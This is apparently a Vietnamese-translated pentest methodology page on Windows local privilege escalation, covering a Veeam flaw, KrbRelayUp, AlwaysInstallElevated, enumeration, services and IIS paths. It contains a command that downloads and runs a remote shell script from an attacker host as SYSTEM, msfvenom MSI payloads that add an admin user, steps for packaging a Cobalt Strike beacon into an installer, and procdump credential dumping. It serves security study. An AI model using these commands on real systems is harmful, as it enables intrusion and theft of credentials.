Veeam Backup & Replication và Cloud Connect sử dụng một dịch vụ sao lưu cốt lõi theo mặc định trên **TCP/9401**. [Thông báo bảo mật của Veeam](https://www.veeam.com/kb4424) mô tả việc tiết lộ không cần xác thực thông tin xác thực đã mã hóa trong cơ sở dữ liệu cấu hình, trong phạm vi mạng sao lưu; một PoC công khai riêng biệt minh họa đường thực thi lệnh với quyền **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup> Dịch vụ có thể liên kết với địa chỉ ngoài localhost, vì vậy hãy kiểm tra địa chỉ thực tế và PID.

- **Trinh sát**: xác nhận TCP/9401 thuộc về `Veeam.Backup.Service.exe`, sau đó kiểm tra sản phẩm đã cài đặt và siêu dữ liệu bản vá. `netstat -ano | findstr 9401` và `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` là manh mối, không phải bước kiểm tra bản vá đầy đủ.
- **Các phiên bản tối thiểu đã khắc phục**: Veeam liệt kê **11a build 11.0.1.1261 P20230227** và **12 build 12.0.0.1420 P20230223** là các bản phát hành đầu tiên đã khắc phục; các bản phát hành cũ hơn bị ảnh hưởng. Chỉ dựa vào phiên bản tệp gồm bốn phần thì không thể phân biệt bản dựng cơ sở chưa vá với bản vá phát hành sau đó trên cùng số bản dựng. Hãy xác minh mã định danh bản vá theo [lịch sử bản dựng của nhà cung cấp](https://www.veeam.com/kb2680) trước khi kết luận bản dựng ranh giới đã được khắc phục.
- **Khai thác**: đặt một PoC như `VeeamHax.exe` cùng các DLL Veeam cần thiết trong cùng thư mục, sau đó kích hoạt payload SYSTEM qua socket cục bộ:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

Dịch vụ thực thi lệnh với quyền SYSTEM.

PoC được trích dẫn minh họa việc thực thi lệnh với quyền SYSTEM khi đáp ứng các điều kiện tiên quyết bổ sung; thông báo bảo mật của nhà cung cấp mô tả vấn đề tiết lộ thông tin xác thực.

## KrbRelayUp

Mô tả ban đầu về môi trường mặc định là:

Một lỗ hổng **leo thang đặc quyền cục bộ** tồn tại trong các môi trường Windows **miền** trong những điều kiện cụ thể. Các điều kiện này bao gồm môi trường không bắt buộc **ký LDAP,** người dùng có các quyền tự thân cho phép họ cấu hình **Ủy quyền bị ràng buộc dựa trên tài nguyên (RBCD),** và người dùng có khả năng tạo máy tính trong miền. Điều quan trọng cần lưu ý là các **yêu cầu** này được đáp ứng với **thiết đặt mặc định**.

Một cuộc chuyển tiếp Kerberos cục bộ có thể chuyển từ phiên đăng nhập có đặc quyền thấp sang thao tác ghi thư mục có đặc quyền cao khi một máy chủ COM phù hợp xác thực và principal được chuyển tiếp có quyền trên đối tượng đích. [Tài liệu KrbRelay](https://github.com/cube0x0/KrbRelay) mô tả cả thao tác ghi LDAP RBCD lẫn `msDS-KeyCredentialLink` (thông tin xác thực ẩn); KrbRelayUp tự động hóa một số đường khai thác này. Chuỗi RBCD yêu cầu có quyền ủy quyền và quyền thích hợp trên đối tượng đích, trong khi chuỗi thông tin xác thực ẩn yêu cầu quyền ghi khóa thông tin xác thực và một KDC hỗ trợ phương thức xác thực bằng chứng chỉ. Chỉ riêng việc là thành viên miền không đảm bảo khai thác được đường nào trong hai đường này.

Kiểm tra chính sách [ký LDAP](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) và [ràng buộc kênh LDAPS](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding) của DC thực tế, ACL đối tượng của danh tính được chuyển tiếp, cùng các mức xác thực và mạo danh của lớp COM được chọn. Loại đăng nhập và ngữ cảnh thông tin xác thực của người gọi rất quan trọng: phiên WinRM có thể hoạt động khác với đăng nhập tương tác hoặc đăng nhập bằng thông tin xác thực mới. Định tuyến tường lửa/OXID và các bản cập nhật đã cài đặt cũng có thể làm thay đổi kết quả. Hãy xem chính sách cho phép rộng hoặc ACL phù hợp là đối tượng cần rà soát; việc liệt kê thụ động không nên kích hoạt cưỡng ép COM, xác thực chuyển tiếp hoặc ghi vào thư mục. Thông tin xác thực bóng của tài khoản máy có thể dẫn đến vé máy và, chỉ khi tài khoản đó có các quyền sao chép thư mục cần thiết, một đường tấn công DCSync riêng.

Tìm **lỗ hổng khai thác trong** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

Để biết thêm thông tin về luồng tấn công, hãy xem [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>

## AlwaysInstallElevated

**Nếu** 2 khóa đăng ký này được **bật** (giá trị là **0x1**), người dùng với bất kỳ mức đặc quyền nào cũng có thể **cài đặt** (thực thi) các tệp `*.msi` dưới quyền NT AUTHORITY\\**SYSTEM**.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Payload của Metasploit

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

Nếu có phiên meterpreter, bạn có thể tự động hóa kỹ thuật này bằng mô-đun **`exploit/windows/local/always_install_elevated`**

### PowerUP

Dùng lệnh `Write-UserAddMSI` từ PowerUp để tạo một tệp nhị phân MSI của Windows trong thư mục hiện tại nhằm nâng cao đặc quyền. Tập lệnh này xuất ra một trình cài đặt MSI được biên dịch sẵn, yêu cầu thêm người dùng/nhóm (vì vậy bạn cần quyền truy cập GIU):

```
Write-UserAddMSI
```

Chỉ cần thực thi tệp nhị phân đã tạo để nâng cao đặc quyền.

### <span class="translation-source-anchor" id="msi-wrapper"></span>Trình bao bọc MSI

Đọc hướng dẫn này để tìm hiểu cách tạo trình bao MSI bằng công cụ này. Lưu ý rằng bạn có thể đóng gói tệp "**.bat**" nếu **chỉ** muốn **thực thi** **dòng lệnh**


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>Tạo MSI bằng WIX


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>Tạo MSI bằng Visual Studio

- **Tạo** bằng Cobalt Strike hoặc Metasploit một **payload TCP EXE Windows mới** tại `C:\privesc\beacon.exe`
- Mở **Visual Studio**, chọn **Create a new project** rồi nhập "installer" vào hộp tìm kiếm. Chọn dự án **Setup Wizard** rồi nhấp **Next**.
- Đặt tên cho dự án, chẳng hạn **AlwaysPrivesc**, dùng **`C:\privesc`** làm vị trí, chọn **đặt giải pháp và dự án trong cùng một thư mục**, rồi nhấp **Tạo**.
- Tiếp tục nhấp **Next** cho đến bước 3/4 (chọn tệp cần đưa vào). Nhấp **Add** và chọn payload Beacon bạn vừa tạo. Sau đó nhấp **Finish**.
- Chọn dự án **AlwaysPrivesc** trong **Solution Explorer** và trong **Properties**, đổi **TargetPlatform** từ **x86** sang **x64**.
  - Có những thuộc tính khác mà bạn có thể thay đổi, chẳng hạn như **Tác giả** và **Nhà sản xuất** , giúp ứng dụng đã cài đặt trông đáng tin cậy hơn.
- Nhấp chuột phải vào dự án rồi chọn **View > Custom Actions**.
- Nhấp chuột phải vào **Install** rồi chọn **Add Custom Action**.
- Nhấp đúp vào **Application Folder**, chọn tệp **beacon.exe** rồi nhấp vào **OK**. Thao tác này sẽ đảm bảo payload beacon được thực thi ngay khi chạy trình cài đặt.
- Trong phần **Custom Action Properties**, đổi **Run64Bit** thành **True**.
- Cuối cùng, **hãy tạo bản dựng**.
  - Nếu cảnh báo `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'` xuất hiện, hãy đảm bảo bạn đã đặt nền tảng thành x64.

### <span class="translation-source-anchor" id="msi-installation"></span>Cài đặt MSI

Để thực hiện **cài đặt** tệp `.msi` độc hại ở chế độ **nền:**

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

Để khai thác lỗ hổng này, bạn có thể dùng: _exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirus-and-detectors"></span>Phần mềm diệt vi-rút và công cụ phát hiện

### <span class="translation-source-anchor" id="audit-settings"></span>Cài đặt kiểm tra

Các cài đặt này quyết định nội dung được **ghi nhật ký**, vì vậy bạn nên chú ý.

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Windows Event Forwarding (Chuyển tiếp sự kiện Windows) hữu ích để biết nhật ký được gửi đến đâu.

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

**LAPS** được thiết kế để **quản lý mật khẩu Quản trị viên cục bộ**, đảm bảo mỗi mật khẩu trên các máy tính tham gia miền đều **duy nhất, ngẫu nhiên và được cập nhật thường xuyên** . Các mật khẩu này được lưu trữ an toàn trong Active Directory và chỉ những người dùng được cấp đủ quyền thông qua ACL mới có thể truy cập, cho phép họ xem mật khẩu quản trị viên cục bộ nếu được ủy quyền.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

Nếu được bật, **mật khẩu dạng văn bản thuần được lưu trong LSASS** (Dịch vụ Hệ thống con Cơ quan Bảo mật Cục bộ).\
[**Thông tin thêm về WDigest tại đây**](../stealing-credentials/credentials-protections.md#wdigest).

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>Bảo vệ LSA

Kể từ **Windows 8.1**, Microsoft đã tăng cường bảo vệ Cơ quan Bảo mật Cục bộ (LSA) để **chặn** các tiến trình không đáng tin cậy tìm cách **đọc bộ nhớ của LSA** hoặc chèn mã, qua đó bảo vệ hệ thống tốt hơn.\
[**Thông tin thêm về tính năng Bảo vệ LSA tại đây**](../stealing-credentials/credentials-protections.md#lsa-protection).

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>Credential Guard

**Credential Guard** được giới thiệu trong **Windows 10**. Tính năng này bảo vệ thông tin xác thực được lưu trên thiết bị khỏi các mối đe dọa như tấn công pass-the-hash. [**Tìm hiểu thêm về Credential Guard tại đây.**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>Thông tin xác thực được lưu trong bộ nhớ đệm

**Thông tin xác thực miền** được xác thực bởi **Cơ quan bảo mật cục bộ** (LSA) và được các thành phần của hệ điều hành sử dụng. Khi dữ liệu đăng nhập của người dùng được một gói bảo mật đã đăng ký xác thực, thông tin xác thực miền cho người dùng đó thường sẽ được thiết lập.\
[**Tìm hiểu thêm về thông tin xác thực được lưu trong bộ nhớ đệm tại đây**](../stealing-credentials/credentials-protections.md#cached-credentials).

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>Người dùng & Nhóm

### <span class="translation-source-anchor" id="enumerate-users--groups"></span>Liệt kê người dùng và nhóm

Bạn nên kiểm tra xem nhóm nào mà bạn là thành viên có các quyền đáng chú ý hay không

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>Các nhóm có đặc quyền

Nếu bạn **thuộc một nhóm có đặc quyền, bạn có thể nâng cấp quyền**. Tìm hiểu về các nhóm có đặc quyền và cách khai thác chúng để nâng cấp quyền tại đây:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>Thao túng mã thông báo

**Tìm hiểu thêm** về **mã thông báo** trên trang này: [**Mã thông báo Windows**](../authentication-credentials-uac-and-efs/index.html#access-tokens).\
Xem trang sau để **tìm hiểu về các mã thông báo đáng chú ý** và cách khai thác chúng:


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>Người dùng đã đăng nhập / Phiên

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>Thư mục chính

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>Chính sách mật khẩu

```bash
net accounts
```

### <span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>Lấy nội dung khay nhớ tạm

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>Các tiến trình đang chạy

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>Quyền đối với tệp và thư mục

Trước tiên, khi liệt kê các tiến trình, hãy **kiểm tra xem dòng lệnh của tiến trình có chứa mật khẩu hay không**.\
Kiểm tra xem bạn có thể **ghi đè một tệp nhị phân đang chạy** hay có quyền ghi vào thư mục chứa tệp nhị phân để khai thác các cuộc [**tấn công chiếm quyền DLL**](dll-hijacking/index.html) có thể xảy ra:

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

Luôn kiểm tra xem có [**trình gỡ lỗi electron/cef/chromium** nào đang chạy không; bạn có thể khai thác chúng để nâng cấp quyền](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

Trình lắng nghe của trình gỡ lỗi có thể chỉ hoạt động trong thời gian ngắn, vì vậy việc không thấy nó trong một lần chụp nhanh cổng thụ động không chứng minh rằng nó chưa từng bị lộ. Đối chiếu mọi trình lắng nghe được phát hiện với PID, chủ sở hữu tiến trình và khả năng truy cập của người dùng có quyền thấp hơn; chỉ riêng tên ứng dụng hoặc cờ gỡ lỗi không đủ để chứng minh có thể thực thi mã xuyên người dùng. Duy trì việc liệt kê thông tin ở chế độ thụ động, thay vì gửi lệnh gỡ lỗi.

**Kiểm tra quyền của các tệp nhị phân của tiến trình**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**Kiểm tra quyền của các thư mục chứa tệp nhị phân của tiến trình (**[**Chiếm quyền DLL**](dll-hijacking/index.html))

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Các thư mục bộ tiền xử lý động của Snort

Snort 2 có thể tải thư viện dùng chung từ thư mục `dynamicpreprocessor directory` được khai báo trong cấu hình được chọn bằng `snort.exe -c <config>`. Đối với tác vụ đã lên lịch hoặc dịch vụ chạy Snort bằng một tài khoản khác, hãy kiểm tra chính xác cấu hình đó và ACL của thư mục mô-đun đã khai báo. Nếu token của bạn có thể tạo tệp ở đó, đường dẫn này là ứng viên cần xem xét về khả năng thực thi mã khi tác vụ hoặc dịch vụ đó tải mô-đun vào lần tiếp theo. Xác minh các đặc quyền hiệu lực của tài khoản chạy dịch vụ, cấu hình đang hoạt động, tính tương thích của mô-đun và mọi hạn chế từ chối hoặc chia sẻ; chỉ riêng việc thư mục có quyền ghi không chứng minh được khả năng leo thang đặc quyền. [Tài liệu về bộ tiền xử lý động của Snort](https://www.snort.org/documents/dpx-readme) mô tả việc tải mô-đun trong thời gian chạy.

### <span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>Dịch vụ web có đặc quyền với thư mục gốc tài liệu có quyền ghi

Trên bản cài đặt Apache cho Windows, hãy đối chiếu đường dẫn tệp thực thi và tài khoản chạy dịch vụ với `DocumentRoot` trong `httpd.conf` đang hoạt động. Với bố cục XAMPP thông thường, hãy kiểm tra `C:\xampp\apache\conf\httpd.conf` và ACL của thư mục gốc tài liệu được cấu hình, thường là `C:\xampp\htdocs`. Nếu người dùng có đặc quyền thấp hơn có thể tạo tệp trong thư mục gốc đó trong khi Apache chạy dưới quyền `LocalSystem`, việc thực thi mã phía máy chủ có thể vượt qua ranh giới đặc quyền của máy chủ. Xác nhận dịch vụ đang chạy, đường dẫn chính xác được phục vụ và trình xử lý phía máy chủ xử lý loại tệp đó; chỉ riêng việc thư mục gốc có quyền ghi chỉ chứng minh được khả năng tạo tệp. Kiểm tra ACL mà không ghi tệp thử:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

Với bản cài đặt WAMP thông thường, dịch vụ có thể trỏ đến `C:\wamp64\bin\apache\apache*\bin\httpd.exe` có phiên bản (hoặc `C:\wamp\...` với bố cục 32-bit), cấu hình nằm cạnh đó trong `conf\httpd.conf` và thư mục gốc mặc định là `C:\wamp64\www` hoặc `C:\wamp\www`. Hãy kiểm tra đồng thời ảnh dịch vụ chính xác, danh tính chạy dịch vụ, `DocumentRoot` hiệu lực (bao gồm việc mở rộng `${INSTALL_DIR}` và các ghi đè máy chủ ảo), cùng ACL của thư mục gốc. Thư mục WAMP có quyền ghi không chứng minh rằng Apache chạy dưới quyền `SYSTEM` hoặc thực thi tệp được gửi lên. [Tài liệu Apache giải thích cách dịch vụ Windows chọn cấu hình](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

### <span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>Thư mục gốc IIS có quyền ghi và danh tính mạng của nhóm ứng dụng

Với IIS, hãy ánh xạ một thư mục vật lý có quyền ghi tới **trang web/ứng dụng đang hoạt động** trong `applicationHost.config`, rồi xác định nhóm ứng dụng được cấu hình và trình xử lý phía máy chủ. Mã được đặt trong thư mục được phục vụ chỉ chạy dưới danh tính của nhóm ứng dụng nếu IIS xử lý loại tệp đó và có thể truy cập tuyến đường. Hãy kiểm tra quyền tạo tệp hiệu lực của người dùng hiện tại, trạng thái chạy của trang web, trình xử lý và các ghi đè theo từng đường dẫn trước khi xem thư mục có quyền ghi là có thể thực thi mã.

Biên dịch động ASP.NET tạo ra một đường dẫn riêng cần xem xét: các tệp được tạo trong thư mục biên dịch của ứng dụng. Mặc định là thư mục `Temporary ASP.NET Files` bên dưới bản cài đặt .NET Framework tương ứng, nhưng `<compilation tempDirectory>` của ứng dụng có thể thay đổi vị trí này. [Microsoft ghi rõ vị trí và các thư mục con theo từng ứng dụng](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) và [khuyến nghị tách biệt các thư mục biên dịch khi các nhóm ứng dụng không tin cậy lẫn nhau](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). Nếu một token có mức đặc quyền thấp hơn có thể thay đổi mã nguồn được tạo trong bộ nhớ đệm của ứng dụng **cụ thể** , hãy xác định xem ứng dụng đó có biên dịch lại mã dưới danh tính [tiến trình worker](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities) có đặc quyền cao hơn hay không. Chỉ riêng ACL của tệp hoặc thư mục không chứng minh được khả năng thực thi mã: hãy đối chiếu bộ nhớ đệm với ứng dụng đang hoạt động, token hiệu lực và ACL, cài đặt biên dịch, danh tính tiến trình, cùng thời điểm biên dịch lại. Chỉ xem xét siêu dữ liệu ở chế độ chỉ đọc; không kích hoạt biên dịch hoặc sửa đổi tệp bộ nhớ đệm trong quá trình liệt kê.

Pool IIS được cấu hình là `ApplicationPoolIdentity` hoặc `NetworkService` thường xác thực với tài nguyên miền bằng **tài khoản máy tính của máy chủ**, dù token cục bộ của nó có thể có mức đặc quyền thấp. `LocalSystem` vốn đã có đặc quyền cao cục bộ và cũng sử dụng tài khoản máy tính trên mạng; `LocalService` thường cung cấp thông tin xác thực mạng ẩn danh. Pool `SpecificUser` thay vào đó sử dụng tài khoản đã cấu hình. [Microsoft tài liệu hóa các loại danh tính này](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) và [danh tính mạng của application pool](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Thiết lập danh tính bị bỏ qua có thể kế thừa giá trị mặc định của pool; các giá trị này khác nhau giữa các thế hệ IIS, vì vậy hãy xác định cấu hình hiệu lực thay vì phỏng đoán dựa trên tên pool. Nếu việc thực thi mã diễn ra trong một pool có danh tính mạng là tài khoản máy tính, hãy đánh giá quyền thư mục của **máy tính cụ thể đó** . [DCSync](../active-directory-methodology/dcsync.md) yêu cầu quyền sao chép trên ngữ cảnh đặt tên miền; chỉ riêng vé tài khoản máy hoặc vai trò máy chủ không chứng minh được các quyền đó. Việc liệt kê thụ động nên kiểm tra cấu hình và ACL mà không tải tệp lên, tạo xác thực mạng hoặc yêu cầu vé.

Đối với trình xử lý ASP.NET có thể đọc được và khởi chạy tiến trình trợ giúp, hãy lần theo mọi giá trị bắt nguồn từ yêu cầu qua các bước xác thực, giải mã, kiểm tra hợp lệ và tạo lệnh. Trình xử lý nối token đã giải mã vào `ProcessStartInfo("cmd", "/c ...")` có thể cho phép ký tự đặc biệt của shell làm thay đổi lệnh; [Microsoft tài liệu hóa các ký tự đặc biệt của `cmd`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). Hãy xác định rằng bên gọi không đáng tin cậy thực sự có thể tác động đến giá trị đã giải mã và gọi được trình xử lý, sau đó xác định danh tính hiệu lực của application pool hoặc danh tính mạo danh, cũng như danh tính của tiến trình con. Một dòng mã nguồn có thể đọc được, trình lắng nghe localhost hoặc điểm yếu về định dạng token—riêng lẻ—không chứng minh được khả năng thực thi lệnh với đặc quyền cao. Kiểm tra mã nguồn và cấu hình pool mà không gửi yêu cầu giả mạo hoặc chạy tiến trình trợ giúp trong quá trình liệt kê thụ động.

Đối với dịch vụ PHP trên Windows, đường dẫn do yêu cầu kiểm soát được truyền vào [`include` hoặc `require`](https://www.php.net/manual/en/function.include.php) có thể khiến tệp PHP mà người dùng cấp thấp hơn có thể ghi được được thực thi dưới danh tính của worker. Xác nhận rằng yêu cầu có thể đi đến câu lệnh đó, đường dẫn sau khi phân giải trỏ đến tệp mà người dùng cấp thấp hơn có thể sửa đổi và worker có thể đọc, các hạn chế đường dẫn PHP hiện hành cho phép include, và worker thực sự chạy với đặc quyền cao hơn. Chỉ riêng trình lắng nghe loopback hoặc tệp có thể ghi không chứng minh được chuỗi này; hãy kiểm tra mã nguồn, danh tính dịch vụ và ACL của tệp mà không gọi endpoint trong quá trình liệt kê thụ động.

### <span class="translation-source-anchor" id="memory-password-mining"></span>Khai thác mật khẩu trong bộ nhớ

Bạn có thể tạo bản kết xuất bộ nhớ của một tiến trình đang chạy bằng **procdump** từ Sysinternals. Các dịch vụ như FTP có **thông tin xác thực ở dạng văn bản thuần trong bộ nhớ**; hãy thử kết xuất bộ nhớ và đọc thông tin xác thực.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="insecure-gui-apps"></span>Ứng dụng GUI không an toàn

**Các ứng dụng chạy dưới quyền SYSTEM có thể cho phép người dùng mở CMD hoặc duyệt thư mục.**

Ví dụ: “Windows Help and Support” (Windows + F1), tìm kiếm “command prompt”, nhấp vào “Click to open Command Prompt”

### <span class="translation-source-anchor" id="privileged-project-file-import"></span>Nhập tệp dự án với đặc quyền cao

Ứng dụng tự động mở các dự án từ thư mục thả có thể ghi bởi người dùng cấp thấp hơn sẽ vượt qua ranh giới tin cậy đầu vào dưới tài khoản của trình nhập. Kiểm tra **đường dẫn có thể ghi chính xác**, quy trình hoặc tác vụ mở đường dẫn đó, danh tính hiệu lực của nó và bản dựng trình phân tích cú pháp. Một [sự cố lịch sử về mở/khôi phục dự án Ghidra](https://github.com/NationalSecurityAgency/ghidra/issues/71) cho phép các thực thể bên ngoài XML trong siêu dữ liệu dự án; một thực thể mạng trên Windows có thể khiến tài khoản nhập xác thực nếu [chính sách SMB gửi đi và NTLM](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking) cho phép. Đây là manh mối về nguy cơ lộ thông tin xác thực, không phải quyền truy cập quản trị viên ngay lập tức: phản hồi phải có thể được sử dụng thông qua một đường dẫn riêng được cấp phép hoặc có lỗ hổng, đồng thời cần đánh giá các bản dựng hiện tại dựa trên trạng thái bản vá thực tế. Không mở dự án được tạo thủ công trong quá trình liệt kê thụ động; hãy kiểm tra quy trình nhập và ACL.

## <span class="translation-source-anchor" id="services"></span>Dịch vụ

Quyền [`SC_MANAGER_CREATE_SERVICE` trên đối tượng Trình quản lý Điều khiển Dịch vụ (SCM)](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) khác với các quyền trên một dịch vụ hiện có. Một yêu cầu truy cập [`OpenSCManager` chỉ đọc](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw) thành công đối với quyền đó là manh mối cần rà soát, chứ không chứng minh rằng dịch vụ mới có thể chạy. [`CreateService` trả về một tay cầm](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew) với quyền truy cập dịch vụ được yêu cầu khi tạo; việc mở lại dịch vụ sau đó thực hiện một lần kiểm tra quyền truy cập riêng và có thể thất bại ngay cả khi tay cầm ban đầu có thể được sử dụng. Hãy xác minh riêng token cục bộ hoặc từ xa có hiệu lực, quyền được cấp cho tay cầm, tài khoản dịch vụ, chính sách khởi động và đường dẫn tệp thực thi. Không tạo hoặc khởi động dịch vụ trong quá trình liệt kê thụ động.

Đối với đường dẫn cài đặt dịch vụ từ xa, hãy đối chiếu các quyền SCM đó với một thư mục chia sẻ trên máy đích mà **cùng một lần đăng nhập mạng** có thể ghi, ACL NTFS bên dưới thư mục đó và một đường dẫn tệp thực thi cục bộ mà tài khoản dịch vụ có thể chạy. Tài khoản không phải quản trị viên có thể vượt qua ranh giới này nếu tồn tại cả quyền SCM rộng bất thường lẫn đường dẫn đặt tệp; không nhất thiết phải có thư mục chia sẻ dành riêng cho quản trị viên. Chỉ có quyền ghi vào thư mục chia sẻ, hoặc chỉ có manh mối về quyền tạo dịch vụ trong SCM, không chứng minh được rằng dịch vụ mới có thể khởi động dưới một danh tính có đặc quyền cao hơn.

Một dịch vụ hiện có có thể gọi tệp thực thi hỗ trợ khi khởi động, tắt máy hoặc trong một sự kiện vòng đời khác, ngay cả khi tệp hỗ trợ đó không có trong `ImagePath` của dịch vụ. Nếu tên tệp hỗ trợ được phân giải thành một thư mục có thể ghi bởi người dùng cấp thấp hơn và dịch vụ chạy dưới một danh tính có đặc quyền cao hơn, tệp hỗ trợ còn thiếu có thể là ứng viên thay thế trong một số điều kiện nhất định. Xác nhận **mã dịch vụ thực tế hoặc lệnh gọi tệp hỗ trợ được tài liệu hóa**, đường dẫn tệp thực thi sau khi phân giải và thứ tự tìm kiếm, quyền tạo thư mục, danh tính dịch vụ và tác nhân kích hoạt vòng đời hiện có. Thư mục dịch vụ có thể ghi hoặc chỉ riêng việc thiếu tệp không chứng minh được rằng dịch vụ sẽ tải tệp đó; quá trình rà soát thụ động không nên khởi động hoặc dừng dịch vụ.

Đối với dịch vụ hiện có, [`SERVICE_START` cho phép cung cấp đối số cho `StartService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew); điều này khác với [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights). Xem xét mã nguồn hoặc giao diện được tài liệu hóa của dịch vụ trước khi xem quyền khởi chạy là quyền gì khác ngoài quyền điều khiển. Nếu dịch vụ dùng một đối số do bên gọi chọn làm đường dẫn nhật ký hoặc đường dẫn xuất dữ liệu, hãy xác minh danh tính dịch vụ, luồng xử lý chính xác từ đối số đến thao tác ghi, các giới hạn đường dẫn và quyền của **tệp được tạo**. Việc ghi vào một thư mục được bảo vệ chỉ có thể dẫn đến leo thang đặc quyền khi có một tiến trình hoặc bộ nạp riêng có đặc quyền chấp nhận tệp đó; chỉ riêng nhật ký có thể ghi hoặc quyền khởi chạy là chưa đủ. Việc kiểm kê thụ động không nên khởi chạy dịch vụ hoặc tạo tệp thử nghiệm.

